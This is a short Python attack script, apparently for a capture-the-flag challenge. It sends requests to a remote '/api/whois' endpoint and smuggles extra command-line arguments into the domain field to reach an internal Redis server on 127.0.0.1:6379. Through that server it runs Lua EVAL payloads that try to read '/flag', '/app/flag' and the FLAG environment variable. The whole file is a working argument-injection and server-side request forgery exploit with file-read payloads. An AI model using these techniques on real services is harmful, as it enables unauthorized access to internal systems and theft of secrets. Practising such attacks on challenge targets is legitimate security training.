#!/usr/bin/env python3
import urllib.parse
import urllib.request
from pathlib import Path

BASE = "http://13e9b7b5e25940d4984da5247fa09d900.chal2.teagod.tech:8003"
OUT = Path(__file__).resolve().parent / "redis_lua"
OUT.mkdir(exist_ok=True)

def api(domain):
    data = urllib.parse.urlencode({"domain": domain}).encode()
    req = urllib.request.Request(BASE + "/api/whois", data=data, headers={
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": "codex-redis-lua-probe",
    }, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

import urllib.error

cmds = [
    "SET x y",
    "set x y",
    "EVAL return(7) 0",
    "EVAL \"return(7)\" 0",
    "EVAL 'return(7)' 0",
    "EVAL \"return redis.call('GET','x')\" 0",
    "EVAL \"return io.open('/flag'):read('*a')\" 0",
    "EVAL \"return io.open('/app/flag'):read('*a')\" 0",
    "EVAL \"return os.getenv('FLAG')\" 0",
    "EVAL \"return package.path\" 0",
    "MODULE LIST",
    "COMMAND",
]

lines = []
for c in cmds:
    st, out = api(f"-h 127.0.0.1 -p 6379 {c}")
    lines.append(f"### {c}\nstatus={st}\n{out[:2000]}\n")

(OUT / "summary.txt").write_text("\n".join(lines), errors="replace")
print((OUT / "summary.txt").read_text())
